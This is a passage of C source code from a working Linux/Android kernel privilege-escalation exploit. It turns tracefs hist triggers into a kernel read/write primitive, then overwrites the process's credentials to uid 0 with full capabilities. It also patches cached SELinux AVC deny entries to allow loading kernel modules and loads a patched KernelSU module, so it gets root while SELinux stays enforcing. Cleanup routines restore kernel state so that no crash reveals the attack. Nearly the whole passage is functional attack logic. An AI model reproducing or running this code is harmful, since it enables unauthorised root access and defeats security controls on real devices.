 */
static int prepare_fake_h(uint64_t task, int hpair[][2], uint8_t *fake_h,
			  uint64_t target, uint64_t v0, uint64_t v1,
			  uint64_t *H_out)
{
	uint8_t ph[FAKE_H_LEN];

	if (pin_cpu(g_cpu_a) != 0) {
		logmsg("[!] prepare_fake_h: pin CPU_A=%d failed\n", g_cpu_a);
		return -1;
	}
	memset(ph, 0x41, sizeof(ph));
	put64(ph, 0x400, FAKE_H_MAGIC);
	if (send(hpair[0][0], ph, FAKE_H_LEN, 0) != FAKE_H_LEN) {
		logmsg("[!] prepare_fake_h: placeholder send errno=%d\n", errno);
		return -1;
	}
	for (int attempt = 0; attempt < 8; attempt++) {
		uint64_t data = 0, mg = 0, f0 = 0;
		int ok = 0;

		if (kread_fd_skb_data(task, hpair[0][1], &data) != 0) {
			logmsg("[*] prepare_fake_h try %d: skb walk failed\n",
			       attempt + 1);
			continue;
		}
		if (kread_u64(data + 0x400, &mg) != 0 ||
		    mg != FAKE_H_MAGIC) {
			logmsg("[*] prepare_fake_h try %d: magic=0x%llx at 0x%llx\n",
			       attempt + 1, (unsigned long long)mg,
			       (unsigned long long)data);
			continue;
		}
		build_fake_h2(fake_h, data, target, v0, v1);
		if (h_reload_nv(hpair, 0, fake_h, 1) != 0) {
			logmsg("[*] prepare_fake_h try %d: reload failed\n",
			       attempt + 1);
			continue;
		}
		/* One kread: if the 1:1 rotation did not put the new payload at
		 * the same chunk, data holds the old placeholder (0x41414141..)
		 * or a freed chunk (SLUB freepointer at 0x400), never this
		 * address-dependent pointer.  v0/v1/name are baked into the same
		 * payload at fixed offsets, so fields[0] matching is sufficient. */
		if (kread_u64(data + 0, &f0) == 0 && f0 == data + 0x1d0)
			ok = 1;
		if (ok) {
			logmsg("[+] prepare_fake_h: fake H at 0x%llx (try %d)\n",
			       (unsigned long long)data, attempt + 1);
			*H_out = data;
			return 0;
		}
		logmsg("[*] prepare_fake_h try %d: payload verify failed (fields[0]=0x%llx, data=0x%llx)\n",
		       attempt + 1, (unsigned long long)f0,
		       (unsigned long long)data);
	}
	return -1;
}

static void fire_t2(void)
{
	trace_on();
	(void)touch_page();
	trace_off();
}

/* 1 if the rss_stat trigger file contains @needle, 0 if not, -1 on error. */
static int trig_text_has(const char *needle)
{
	static char tb[4096];
	int n = read_small(TRIGGER_PATH, tb, sizeof tb);

	if (n < 0)
		return -1;
	return strstr(tb, needle) != NULL;
}

/* Fire T2 with a 2-var payload aimed at @target until @target[0] and
 * @target[1] both equal @target (kread-verified).  Only valid once the
 * global_trace.hist_vars loop is closed (kreads are safe again). */
static int t2_selfloop(uint64_t H, int hpair[][2], int idx, uint8_t *fh,
		       uint64_t target, const char *what)
{
	for (int t = 0; t < 4; t++) {
		uint64_t nv2[2] = { 0, 0 };

		build_fake_h2(fh, H, target, target, target);
		if (h_reload_nv(hpair, idx, fh, 6) != 0) {
			logmsg("[!] cleanup: %s reload failed\n", what);
			return -1;
		}
		fire_t2();
		if (kread_bytes(target, nv2, 16) == 0 &&
		    nv2[0] == target && nv2[1] == target) {
			logmsg("[+] cleanup: %s self-loop ok\n", what);
			return 0;
		}
		logmsg("[*] cleanup: %s try %d (0x%llx / 0x%llx)\n", what, t,
		       (unsigned long long)nv2[0],
		       (unsigned long long)nv2[1]);
	}
	return -1;
}

/*
 * Deep cleanup, phase 1 (T2 still registered; uses T2 writes + kreads).
 *
 * T2 is registered and tr->hist_vars still holds the dangling hist_var_data
 * from T2's parse (destroy_hist_data ran without remove_hist_vars), which is
 * why kreads are unsafe once T2 is live.  T2 is also the only write
 * primitive we have, so the order is forced:
 *
 *   1. T2 write: global_trace.hist_vars head -> self-loop; kread-verify.
 *      From here the list is empty and kreads are safe again.
 *   2. kread named_triggers head: next == T2+ETD_NAMED_LIST, prev == D+0x58;
 *      recover T2 and sanity-check its fields.
 *   3. T2 write: named_triggers head -> self-loop; kread-verify.
 *   4. T2 write: T2->named_list -> self; kread-verify.  (del_named_trigger's
 *      list_del must not write through the fake D again.)
 *
 * Then the caller does the last T2 write (restore_creds) and phase 2.
 */
static int cleanup_phase1(uint64_t H, int hpair[][2], int idx, uint8_t *fh,
			  uint64_t named, uint64_t D, uint64_t slide_global_trace)
{
	uint64_t hv = slide_global_trace + TA_HIST_VARS;
	uint64_t t2, nn = 0, np = 0;

	/* 1: close tr->hist_vars (dangling var_data from T2's parse).
	 * Reload (1:1 rotation of the queued dgrams) + fire, then verify
	 * with a kread of the head.  A verify kread while the list is
	 * still open is survivable: the dangling hist_data chunk is a
	 * kmalloc-2k object that our own dgrams constantly recycle, so it
	 * holds our payload's (valid) fake fields rather than garbage. */
	for (int attempt = 0; attempt < 4; attempt++) {
		uint64_t nv2[2] = { 0, 0 };

		build_fake_h2(fh, H, hv, hv, hv);
		if (h_reload_nv(hpair, idx, fh, 6) != 0) {
			logmsg("[!] cleanup: hv reload failed\n");
			return -1;
		}
		fire_t2();
		if (kread_bytes(hv, nv2, 16) == 0 && nv2[0] == hv &&
		    nv2[1] == hv) {
			logmsg("[+] cleanup: global_trace.hist_vars head self-loop (try %d)\n",
			       attempt + 1);
			goto hv_closed;
		}
		logmsg("[!] cleanup: hist_vars head open try %d (0x%llx / 0x%llx)\n",
		       attempt + 1, (unsigned long long)nv2[0],
		       (unsigned long long)nv2[1]);
	}
	return -1;
 hv_closed:

	/* 2: recover T2 from the named list head (next = T2+NAMED_LIST). */
	{
		uint64_t hd[2] = { 0, 0 };

		if (kread_bytes(named, hd, 16) != 0) {
			logmsg("[!] cleanup: kread named_triggers head failed\n");
			return -1;
		}
		nn = hd[0];
		np = hd[1];
	}
	logmsg("[*] cleanup: named head next=0x%llx prev=0x%llx (D=0x%llx)\n",
	       (unsigned long long)nn, (unsigned long long)np,
	       (unsigned long long)D);
	if ((nn >> 48) != 0xffff || (np >> 48) != 0xffff)
		return -1;
	t2 = nn - ETD_NAMED_LIST;
	{
		uint64_t t2f[2] = { 0, 0 };

		if (kread_bytes(t2 + ETD_PRIVATE_DATA, &t2f[0], 8) != 0 ||
		    t2f[0] != H) {
			logmsg("[!] cleanup: T2 private_data != H\n");
			return -1;
		}
		if (kread_bytes(t2 + ETD_NAMED_DATA, &t2f[1], 8) != 0 ||
		    t2f[1] != D) {
			logmsg("[!] cleanup: T2 named_data != D\n");
			return -1;
		}
	}
	logmsg("[+] cleanup: T2=0x%llx verified\n", (unsigned long long)t2);

	/* 3: empty the named list head. */
	if (t2_selfloop(H, hpair, idx, fh, named, "named head") != 0)
		return -1;
	/* 4: cut T2 out of the (now empty) named list. */
	if (t2_selfloop(H, hpair, idx, fh, t2 + ETD_NAMED_LIST,
			"T2 named_list") != 0)
		return -1;
	return 0;
}

/*
 * Restore task->real_cred and task->cred to the creds captured in S6.
 *
 * This must be the LAST T2 write.  The exploit's direct pointer swap to
 * &init_cred never adjusted cred->usage; init_cred's runtime usage is 2
 * (vmlinux .data has 4, but PID1's exec dropped two references), so exiting
 * while task->cred == &init_cred makes exit_creds decrement it twice
 * (2 -> 1 -> 0) -> __put_cred -> call_rcu -> put_cred_rcu ->
 * kmem_cache_free(cred_jar, init_cred) on a .data address -> page fault
 * (PANIC_ON_OOPS).  With the original pointers back (their refcounts were
 * never touched by the raw swap), exit_creds releases our real creds
 * exactly as a normal exit would.
 */
static int restore_creds(uint64_t H, int hpair[][2], int idx, uint8_t *fh,
			 uint64_t task, uint64_t real_cred_v, uint64_t cred_v,
			 uid_t orig_uid, uid_t orig_euid)
{
	for (int t = 0; t < 8; t++) {
		uint64_t u2[2] = { 0, 0 };

		build_fake_h2(fh, H, task + TASK_REAL_CRED, real_cred_v, cred_v);
		if (h_reload_nv(hpair, idx, fh, 6) != 0)
			break;
		fire_t2();
		if (getuid() == orig_uid && geteuid() == orig_euid) {
			if (kread_bytes(task + TASK_REAL_CRED, u2, 16) == 0 &&
			    u2[0] == real_cred_v && u2[1] == cred_v) {
				logmsg("[+] cleanup: creds restored uid=%u euid=%u, pointers verified (try %d)\n",
				       (unsigned)getuid(), (unsigned)geteuid(), t + 1);
				return 0;
			}
			logmsg("[!] cleanup: cred restore uid=%u but pointer mismatch (0x%llx / 0x%llx), retrying\n",
			       (unsigned)getuid(), (unsigned long long)u2[0],
			       (unsigned long long)u2[1]);
		} else {
			logmsg("[*] cleanup: cred restore try %d (uid=%u euid=%u)\n",
			       t + 1, (unsigned)getuid(), (unsigned)geteuid());
		}
	}
	logmsg("[!] cleanup: cred restore failed uid=%u euid=%u\n",
	       (unsigned)getuid(), (unsigned)geteuid());
	return -1;
}

/*
 * Deep cleanup, phase 2 (T2 still registered; no T2 writes left):
 *
 *   5. remove T2 via tracefs: ops->free == event_hist_trigger_named_free:
 *      event_hist_trigger_free(fake D) only decrements fake D's ref
 *      (0x41414142 -> 0x41414141, never frees it), then del_named_trigger +
 *      trigger_data_free free the real T2.  Verify via the trigger file.
 *   6. remove the read trigger (frees its hist_var_data node normally).
 *   7. tracing_on=0, drop the enable/disable triggers.
 *   8. best-effort synth delete (refcount should be back to 0 now).
 *
 * On any failure the caller must keep D/H alive (park): T2 may still be
 * registered.  Returns 0 only when T2 and the read trigger are gone.
 */
static int cleanup_phase2(int synth_en_fd)
{
	char cmd[256];
	int rc;

	/* 5: remove T2 -- frees the real T2 only; fake D just loses 1 ref. */
	snprintf(cmd, sizeof(cmd), "!" T2_TRIGGER_FMT, g_tid);
	rc = write_trig(cmd);
	logmsg("[*] cleanup: remove T2 rc=%d (%s)\n", rc,
	       rc ? strerror(-rc) : "ok");
	rc = trig_text_has("name=foo");
	if (rc != 0) {
		logmsg("[!] cleanup: T2 still registered (has=%d)\n", rc);
		trace_reset_buffer();
		return -1;
	}
	logmsg("[+] cleanup: T2 removed\n");

	/* 6: remove the read trigger. */
	rc = write_trig(READ_TRIGGER_RM);
	logmsg("[*] cleanup: remove read trigger rc=%d\n", rc);
	rc = trig_text_has("hist:");
	if (rc != 0) {
		logmsg("[!] cleanup: hist trigger still present (has=%d)\n", rc);
		trace_reset_buffer();
		return -1;
	}

	/* 7: stop tracing, drop the enable/disable triggers. */
	(void)write_str(TRACING_ON, "0\n");
	rc = write_trig("!disable_event:kmem:kmem_cache_alloc\n");
	logmsg("[*] cleanup: !disable_event rc=%d\n", rc);
	rc = write_trig("!enable_event:synthetic:" SYNTH_NAME "\n");
	logmsg("[*] cleanup: !enable_event synth rc=%d\n", rc);

	/* 8: delete the synth event.  The enable_event trigger fired at least
	 * once (during kreads), which cleared EVENT_FILE_FL_SOFT_DISABLED on
	 * the synth event file; removing the trigger therefore leaves
	 * EVENT_FILE_FL_ENABLED set and synth_event_delete() fails with
	 * -EBUSY.  Clear the enable bit through the fd opened as root before
	 * restore_creds, then delete the event. */
	if (synth_en_fd >= 0) {
		ssize_t wn = write(synth_en_fd, "0\n", 2);
		int we = errno;

		close(synth_en_fd);
		logmsg("[*] cleanup: synth enable=0 write=%zd errno=%d\n",
		       wn, wn == 2 ? 0 : we);
	} else {
		logmsg("[!] cleanup: no pre-opened synth enable fd\n");
	}
	rc = write_str(SYNTH_PATH, "!" SYNTH_NAME "\n");
	logmsg("[*] cleanup: synth delete rc=%d (%s)\n", rc,
	       rc ? strerror(-rc) : "ok");
	{
		static char sb[1024];
		int n = read_small(SYNTH_PATH, sb, sizeof sb);
		int left = (n > 0 && strstr(sb, SYNTH_NAME) != NULL);

		logmsg("[*] cleanup: synthetic_events has " SYNTH_NAME "=%d\n",
		       left);
	}

	rc = trig_text_has("hist:");
	if (rc < 0) {
		logmsg("[!] cleanup: trigger file unreadable\n");
		trace_reset_buffer();
		return -1;
	}
	logmsg("[+] cleanup: trigger file clean (hist left=%d)\n", rc);
	/* Drop the ring buffer contents (last T2 fire / rss_stat records) so
	 * no kernel pointers or synthesised reads stay in the 0666 trace file. */
	trace_reset_buffer();
	logmsg("[*] cleanup: trace buffer reset\n");
	return 0;
}

/* ------------------------------------------------------------------ */
/* enforcing=1 path (CVE97935_ENFORCING=1): selinux_state is never written   */
/* ------------------------------------------------------------------ */
/*
 * The process keeps its shell SID for the whole T2 phase: it never swaps
 * task->cred to init_cred (kernel SID) and never flips selinux_state.
 * Instead:
 *   - the own cred is patched in place via T2 fires: uid/euid blocks + full
 *     cap_permitted/cap_effective (uid=0..fsgid=0, SID stays shell, which
 *     keeps the tracefs / socketpair access the T2 fires and kreads need);
 *   - two AVC deny nodes on our own SID pair are rewritten with one T2
 *     16-byte write each (avc_node+8: tclass/pad/allowed/auditallow/
 *     auditdeny; seqno/xp_node/list untouched):
 *       (sid,sid,SECCLASS_CAPABILITY=5)  allowed |= CAP_SYS_MODULE
 *       (sid,sid,SECCLASS_SYSTEM=4)      allowed |= SYSTEM__MODULE_LOAD
 *     The nodes are auto-inserted by the miss path of a denied
 *     init_module() check (avc_perm_nonode -> avc_compute_av -> avc_insert)
 *     and found by walking selinux_avc.avc_cache.slots[avc_hash(...)];
 *     the AVC shrinker can reclaim an inserted node at any time, so
 *     class 5 and class 4 are re-paired (re-ensure class 5, tiny
 *     init_module probe, ensure class 4) until both are in place;
 *   - init_module() (not finit_module) loads the in-memory ko.patched.ko:
 *     the file==NULL branch only asks for (sid,sid,system:module_load);
 *   - kernelsu_init() late-load calls escape_to_root_for_init() which
 *     commit_creds() a copy of our patched cred with SID u:r:ksu:s0 (uid
 *     and caps unchanged), and apply_kernelsu_rules() -> reset_avc_cache()
 *     flushes the two patched nodes.  ksud staging/label, cleanup phase 2
 *     and the in-engine userspace stage (ksud install, feature set, Nova
 *     launch) then run as uid 0 in the ksu domain.
 * The old permissive path (W3 + W1+W2 + finit_module + restore creds) is
 * untouched and stays available without CVE97935_ENFORCING / --enforcing.
 */

static inline uint32_t enf_ror32(uint32_t x, int n)
{
	return (x >> n) | (x << (32 - n));
}

/* Shipped-kernel avc_hash (murmur3 style; verified against the vmlinux
 * avc_has_perm_noaudit disassembly and 99490's on-device bucket check
 * hash(85,85,4) == 131). */
static uint32_t avc_bucket(uint32_t ssid, uint32_t tsid, uint32_t tclass)
{
	const uint32_t c1 = 0xcc9e2d51u, c2 = 0x1b873593u, c3 = 0xe6546b64u;
	uint32_t w9 = enf_ror32(ssid * c1, 17) * c2;
	uint32_t w11 = enf_ror32(tsid * c1, 17) * c2;
	uint32_t w8 = enf_ror32(tclass * c1, 17) * c2;

	w9 = enf_ror32(w9, 19);
	w9 = (w9 + (w9 << 2)) + c3;
	w9 ^= w11;
	w9 = enf_ror32(w9, 19);
	w9 = (w9 + (w9 << 2)) + c3;
	w8 ^= w9;
	w8 = enf_ror32(w8, 19);
	w8 = (w8 + (w8 << 2)) + c3;
	w8 ^= w8 >> 16;
	w8 *= 0x85ebca6bu;
	w8 ^= w8 >> 13;
	w8 *= 0xc2b2ae35u;
	w8 ^= w8 >> 16;
	return w8 & (AVC_SLOTS - 1);
}

static int enf_read_file(const char *path, uint8_t **out, size_t *out_len)
{
	struct stat st;
	uint8_t *buf;
	size_t off = 0;
	int fd = open(path, O_RDONLY | O_CLOEXEC);

	if (fd < 0)
		return -1;
	if (fstat(fd, &st) != 0 || st.st_size <= 0 ||
	    (uint64_t)st.st_size > (64ULL << 20)) {
		close(fd);
		return -1;
	}
	buf = malloc((size_t)st.st_size);
	if (!buf) {
		close(fd);
		return -1;
	}
	while (off < (size_t)st.st_size) {
		ssize_t n = read(fd, buf + off, (size_t)st.st_size - off);

		if (n <= 0) {
			free(buf);
			close(fd);
			return -1;
		}
		off += (size_t)n;
	}
	close(fd);
	*out = buf;
	*out_len = off;
	return 0;
}

static long enf_init_module(const void *buf, size_t len, const char *params)
{
	return init_module_mem(buf, len, params ? params : "");
}

static int enf_t2_write(uint64_t H, int hpair[][2], int hp_idx, uint8_t *fh,
			uint64_t target, uint64_t v0, uint64_t v1)
{
	build_fake_h2(fh, H, target, v0, v1);
	if (h_reload_nv(hpair, hp_idx, fh, 6) != 0)
		return -1;
	fire_t2();
	return 0;
}

static int avc_walk_bucket(uint64_t avc_base, uint32_t sid, uint32_t tclass,
			   uint32_t bucket, uint64_t *node_out)
{
	uint64_t slot = avc_base + AVC_CACHE_OFF + (uint64_t)bucket * 8;
	uint64_t link = 0;

	if (kread_u64(slot, &link) != 0)
		return -1;
	for (int hop = 0; hop < 8 && link; hop++) {
		uint64_t node = link - AVC_NODE_LIST_OFF;
		uint64_t next = 0;
		uint16_t tc = 0, ss_lo = 0, ts_lo = 0;
		int match = 0;

		if ((node >> 48) != 0xffff)
			return -1;
		/* avc_node starts with ssid(u32), tsid(u32), tclass(u16).
		 * Reading the full qword through kread_raw is expensive because
		 * every 0x00 byte needs a separate kread_raw call.  For the
		 * 16-bit SID range used by this policy, read only the low 16
		 * bits of ssid/tsid plus the 2-byte tclass. */
		if (sid <= 0xffff) {
			if (kread_bytes(node, &ss_lo, 2) != 0 ||
			    kread_bytes(node + 4, &ts_lo, 2) != 0 ||
			    kread_bytes(node + 8, &tc, 2) != 0)
				return -1;
			match = (ss_lo == (uint16_t)sid &&
				 ts_lo == (uint16_t)sid &&
				 tc == (uint16_t)tclass);
		} else {
			uint64_t q = 0;

			if (kread_u64(node, &q) != 0 ||
			    kread_bytes(node + 8, &tc, 2) != 0)
				return -1;
			match = (q == (((uint64_t)sid << 32) | (uint64_t)sid) &&
				 tc == (uint16_t)tclass);
		}
		if (match) {
			*node_out = node;
			return 0;
		}
		if (kread_u64(node + AVC_NODE_LIST_OFF, &next) != 0)
			return -1;
		link = next;
	}
	return -1;
}

/* Bucket lookup only: the shipped murmur avc_hash was verified on-device
 * with --avctest (live nodes hash to the slot they are linked in). */
static int avc_find_node(uint64_t avc_base, uint32_t sid, uint32_t tclass,
			 uint64_t *node_out)
{
	uint32_t b = avc_bucket(sid, sid, tclass);

	return avc_walk_bucket(avc_base, sid, tclass, b, node_out);
}

/*
 * Make sure the (sid,sid,tclass) AVC node allows @want_bit.
 * The T2 payload is held at the neutral caps write (target=cred+0x38,
 * values CRED_CAP_FULL: idempotent, same values as step 4) while kreads run, so
 * kread-triggered T2 fires never write a foreign node; a missing node is
 * created by calling init_module(tiny) (miss -> avc_insert); one T2
 * 16-byte fire at node+8 writes [tclass|pad, allowed=want_bit,
 * auditallow=0, auditdeny=~0] (shell->shell capability/system policy is
 * empty, so allowed was 0); the payload goes neutral again before the
 * verify kread.  Each kread_raw costs 66 fresh arena pages (touch_page),
 * so the hot path is kept to slot + q + tclass(2B) + link + verify(4B).
 */
static int enf_avc_ensure(uint64_t avc_base, uint32_t sid, uint32_t tclass,
			  uint32_t want_bit, uint64_t H, int hpair[][2],
			  int hp_idx, uint8_t *fake_h, uint64_t neutral_tgt,
			  int *pneutral)
{
	uint8_t tiny[64];
	uint64_t node = 0;

	memset(tiny, 0, sizeof tiny);
	for (int attempt = 0; attempt < 6; attempt++) {
		uint64_t v0, v1, link = 0;
		uint32_t b = avc_bucket(sid, sid, tclass);
		uint64_t slot = avc_base + AVC_CACHE_OFF + (uint64_t)b * 8;
		uint8_t nb = 0;

		if (!*pneutral) {
			build_fake_h2(fake_h, H, neutral_tgt,
				      CRED_CAP_FULL, CRED_CAP_FULL);
			if (h_reload_nv(hpair, hp_idx, fake_h, 6) != 0) {
				logmsg("[!] ENF avc tclass=%u: neutral reload failed\n",
				       tclass);
				continue;
			}
			*pneutral = 1;
		}
		if (avc_find_node(avc_base, sid, tclass, &node) != 0) {
			/* force the kernel check so the deny node gets inserted */
			long trc = enf_init_module(tiny, sizeof tiny, "");

			if (avc_find_node(avc_base, sid, tclass, &node) != 0) {
				logmsg("[*] ENF avc tclass=%u: node absent after trigger rc=%ld (try %d)\n",
				       tclass, trc, attempt + 1);
				/* -EPERM means capable() failed before the
				 * module_load check: the patched capability
				 * node was reclaimed from the AVC cache (or
				 * module loading is otherwise blocked).  Leave
				 * it to the caller to re-patch class 5. */
				if (trc == -EPERM)
					break;
				continue;
			}
		}
		if (kread_u64(slot, &link) != 0 ||
		    link != node + AVC_NODE_LIST_OFF) {
			logmsg("[*] ENF avc tclass=%u: node 0x%llx left bucket (link=0x%llx), retry\n",
			       tclass, (unsigned long long)node,
			       (unsigned long long)link);
			continue;
		}
		v0 = (uint64_t)tclass | ((uint64_t)want_bit << 32);
		v1 = 0xffffffff00000000ULL;	/* auditallow 0, auditdeny ~0 */
		logmsg("[*] ENF avc tclass=%u node=0x%llx: allowed -> 0x%x\n",
		       tclass, (unsigned long long)node, want_bit);
		if (enf_t2_write(H, hpair, hp_idx, fake_h,
				 node + AVC_NODE_TC_OFF, v0, v1) != 0) {
			*pneutral = 0;
			logmsg("[!] ENF avc tclass=%u: payload reload failed\n", tclass);
			continue;
		}
		*pneutral = 0;
		/* back to the neutral (idempotent caps) payload before the verify kread */
		build_fake_h2(fake_h, H, neutral_tgt,
			      CRED_CAP_FULL, CRED_CAP_FULL);
		if (h_reload_nv(hpair, hp_idx, fake_h, 6) == 0)
			*pneutral = 1;
		{
			int bit = __builtin_ctz(want_bit);
			uint64_t vaddr = node + AVC_NODE_TC_OFF + 4 +
					 (uint64_t)(bit / 8);
			uint8_t want_byte = (uint8_t)(1u << (bit & 7));

			if (kread_u8(vaddr, &nb) == 0 && (nb & want_byte)) {
				logmsg("[+] ENF avc tclass=%u node=0x%llx patched bit=0x%x (try %d)\n",
				       tclass, (unsigned long long)node, want_bit,
				       attempt + 1);
				return 0;
			}
		}
		logmsg("[!] ENF avc tclass=%u: verify failed byte=0x%x bit=0x%x (try %d)\n",
		       tclass, (unsigned)nb, want_bit, attempt + 1);
	}
	return -1;
}

/*
 * Ensure both AVC nodes needed by the KSU module load:
 *   (sid,sid,SECCLASS_CAPABILITY=5)  allowed |= CAP_SYS_MODULE
 *   (sid,sid,SECCLASS_SYSTEM=4)      allowed |= module_load
 *
 * The AVC cache is bounded (cache_threshold=512) and its shrinker reclaims
 * nodes constantly during boot (sysfs avc/cache_stats shows alloc ~ reclaim).
 * If the freshly patched capability node is reclaimed before the class-4
 * probe, init_module(tiny) fails at capable() with -EPERM *before* the
 * module_load permission is checked, so the class-4 deny node is never
 * inserted and a class-4-only retry loop can never make progress.  Patch
 * class 5, run the probe immediately, then find/patch class 4; whenever the
 * class-4 node is still missing after the probe, re-patch class 5 and start
 * the pair again (this also handles a duplicate deny node inserted at the
 * bucket head by another shell-domain task while our node was cached).
 */
static int enf_avc_pair(uint64_t avc_base, uint32_t sid, uint64_t H,
			int hpair[][2], int hp_idx, uint8_t *fake_h,
			uint64_t neutral_tgt, int *pneutral)
{
	uint8_t tiny[64];
	long trc;
	int have4;

	memset(tiny, 0, sizeof tiny);
	for (int round = 0; round < 8; round++) {
		uint64_t node4 = 0;

		if (enf_avc_ensure(avc_base, sid, SECCLASS_CAPABILITY_K,
				   CAP_SYS_MODULE_BIT, H, hpair, hp_idx, fake_h,
				   neutral_tgt, pneutral) != 0) {
			logmsg("[!] ENF avc pair round %d: capability node failed\n",
			       round + 1);
			continue;
		}
		trc = enf_init_module(tiny, sizeof tiny, "");
		have4 = avc_find_node(avc_base, sid, SECCLASS_SYSTEM_K,
				      &node4) == 0;
		logmsg("[*] ENF avc pair round %d: probe rc=%ld sys_node=%d\n",
		       round + 1, trc, have4);
		if (!have4 && trc == -EPERM) {
			/* capable() failed: capability node reclaimed (or
			 * module load blocked); re-patch class 5 and probe again */
			continue;
		}
		if (enf_avc_ensure(avc_base, sid, SECCLASS_SYSTEM_K,
				   SYSTEM_MODULE_LOAD_BIT, H, hpair, hp_idx,
				   fake_h, neutral_tgt, pneutral) == 0) {
			logmsg("[+] ENF avc pair ready (round %d)\n",
			       round + 1);
			return 0;
		}
	}
	return -1;
}

/* Current cred caps via capget(2): no kread needed.  Returns 0 when
 * cap_permitted and cap_effective both equal CRED_CAP_FULL, 1 on mismatch
 * (actual values returned through got_perm and got_eff), negative errno on
 * syscall failure. */
static int enf_caps_check(uint64_t *got_perm, uint64_t *got_eff)
{
	struct {
		uint32_t version;
		int pid;
	} hdr;
	struct {
		uint32_t effective;
		uint32_t permitted;
		uint32_t inheritable;
	} d[2];
	uint64_t perm, eff;

	memset(d, 0, sizeof d);
	hdr.version = 0x20080522u;	/* _LINUX_CAPABILITY_VERSION_3 */
	hdr.pid = 0;
	if (syscall(SYS_capget, &hdr, d) != 0)
		return -errno;
	perm = (uint64_t)d[0].permitted | ((uint64_t)d[1].permitted << 32);
	eff = (uint64_t)d[0].effective | ((uint64_t)d[1].effective << 32);
	*got_perm = perm;
	*got_eff = eff;
	return (perm == CRED_CAP_FULL && eff == CRED_CAP_FULL) ? 0 : 1;
}

/* Verify the in-place cred patch: uid/euid/gid/egid and capget() (all
 * syscalls, free).  Re-fire uid or caps if missing. */
static int enf_cred_verify(uint64_t H, int hpair[][2], int hp_idx,
			   uint8_t *fh, uint64_t cred_v)
{
	for (int t = 0; t < 4; t++) {
		uint64_t perm = 0, eff = 0;
		int cc;

		if (getuid() != 0 || geteuid() != 0 ||
		    getgid() != 0 || getegid() != 0) {
			logmsg("[*] ENF uid recheck: uid=%u euid=%u -> refire\n",
			       (unsigned)getuid(), (unsigned)geteuid());
			(void)enf_t2_write(H, hpair, hp_idx, fh,
					   cred_v + CRED_UID_BLOCK, 0, 0);
			(void)enf_t2_write(H, hpair, hp_idx, fh,
					   cred_v + CRED_EUID_BLOCK, 0, 0);
			continue;
		}
		cc = enf_caps_check(&perm, &eff);
		if (cc == 0) {
			logmsg("[+] ENF cred verified: uid..fsgid=0 caps=0x%llx (capget)\n",
			       (unsigned long long)CRED_CAP_FULL);
			return 0;
		}
		if (cc < 0) {
			logmsg("[!] ENF cred verify: capget failed errno=%d\n",
			       -cc);
			return -1;
		}
		logmsg("[*] ENF cred verify try %d: perm=0x%llx eff=0x%llx -> refire caps\n",
		       t, (unsigned long long)perm, (unsigned long long)eff);
		(void)enf_t2_write(H, hpair, hp_idx, fh,
				   cred_v + CRED_CAP_PERMITTED,
				   CRED_CAP_FULL, CRED_CAP_FULL);
	}
	return -1;
}

static int enf_run(uint64_t H, uint64_t D, uint64_t named, uint64_t cred_v,
		   int hpair[6][2], int hp_idx, uint8_t *fake_h,
		   uint64_t slide_global_trace)
{
	uint64_t avc_base = LINK_SELINUX_AVC + g_slide;
	uint64_t tsec = 0;
	uint64_t neutral = cred_v + CRED_CAP_PERMITTED;
	uint8_t *ko = NULL;
	size_t ko_len = 0;
	char params[384] = "allow_shell=1";
	uint32_t sid = 0;
	int payload_neutral = 0;
	int rc;

	logmsg("[*] ENF start: cred=0x%llx avc_base=0x%llx\n",
	       (unsigned long long)cred_v, (unsigned long long)avc_base);

	/* 1) current SID (cred->security->sid); it stays shell throughout */
	if (kread_u64(cred_v + CRED_SECURITY, &tsec) != 0 ||
	    (tsec >> 48) != 0xffff || (tsec & 7) != 0) {
		logmsg("[-] ENF kread cred->security failed\n");
		return park_if_live();
	}
	if (kread_u32(tsec + 4, &sid) != 0 || sid == 0) {
		logmsg("[-] ENF kread tsec->sid failed\n");
		return park_if_live();
	}
	logmsg("[*] ENF sid=%u tsec=0x%llx bucket(cap class %u)=%u bucket(sys class %u)=%u\n",
	       sid, (unsigned long long)tsec, SECCLASS_CAPABILITY_K,
	       avc_bucket(sid, sid, SECCLASS_CAPABILITY_K), SECCLASS_SYSTEM_K,
	       avc_bucket(sid, sid, SECCLASS_SYSTEM_K));

	/* 2) bundle prep + read ko.patched.ko + params (pre-T2, shell SID) */
	if (!g_bundle_dir) {
		logmsg("[-] ENF needs --bundle DIR --out DIR (manager KO image)\n");
		return park_if_live();
	}
	if (bundle_prep_finish() != 0 || !g_bundle_ready) {
		logmsg("[-] ENF bundle prep failed\n");
		return park_if_live();
	}
	if (enf_read_file(g_ko_patched, &ko, &ko_len) != 0 || ko_len < 64) {
		logmsg("[-] ENF read %s failed\n", g_ko_patched);
		return park_if_live();
	}
	if (g_param_path[0]) {
		FILE *pf = fopen(g_param_path, "r");

		if (pf) {
			if (fgets(params, sizeof params, pf)) {
				char *nl = strchr(params, '\n');
				char *cr = strchr(params, '\r');

				if (nl)
					*nl = 0;
				if (cr)
					*cr = 0;
			}
			fclose(pf);
		}
		if (!params[0])
			snprintf(params, sizeof params, "allow_shell=1");
	}
	logmsg("[+] ENF ko image %zu B params='%s'\n", ko_len, params);

	/* 3) preload the caps payload (kreads still safe) + register T2 */
	build_fake_h2(fake_h, H, cred_v + CRED_CAP_PERMITTED,
		      CRED_CAP_FULL, CRED_CAP_FULL);
	{
		int ok = 0;

		for (int t = 0; t < 4 && !ok; t++) {
			uint64_t m = 0;

			if (h_reload_nv(hpair, hp_idx, fake_h, 6) != 0)
				continue;
			if (kread_u64(H + 0x400, &m) == 0 &&
			    m == FAKE_H_MAGIC)
				ok = 1;
			else
				logmsg("[*] ENF preload try %d magic=0x%llx\n", t,
				       (unsigned long long)m);
		}
		if (!ok) {
			logmsg("[-] ENF caps payload preload failed\n");
			return park_if_live();
		}
	}
	logmsg("[+] ENF caps payload in place (magic)\n");
	(void)write_trig(READ_TRIGGER_RM);
	if (pin_cpu(g_cpu_b) != 0) {
		logmsg("[-] ENF pin CPU_B failed\n");
		return park_if_live();
	}
	{
		char cmd[256];

		snprintf(cmd, sizeof(cmd), T2_TRIGGER_FMT, g_tid);
		rc = write_trig(cmd);
		if (rc) {
			logmsg("[-] ENF T2 registration rc=%d (%s)\n", rc,
			       strerror(-rc));
			return park_if_live();
		}
		logmsg("[+] ENF T2 registered (selinux_state untouched)\n");
	}
	/* From here until cleanup_phase1 closes global_trace.hist_vars:
	 * NO kreads. */

	/* 4) cred patch in place: caps, uid block, euid block */
	fire_t2();
	if (enf_t2_write(H, hpair, hp_idx, fake_h,
			 cred_v + CRED_UID_BLOCK, 0, 0) != 0)
		logmsg("[!] ENF uid block reload failed\n");
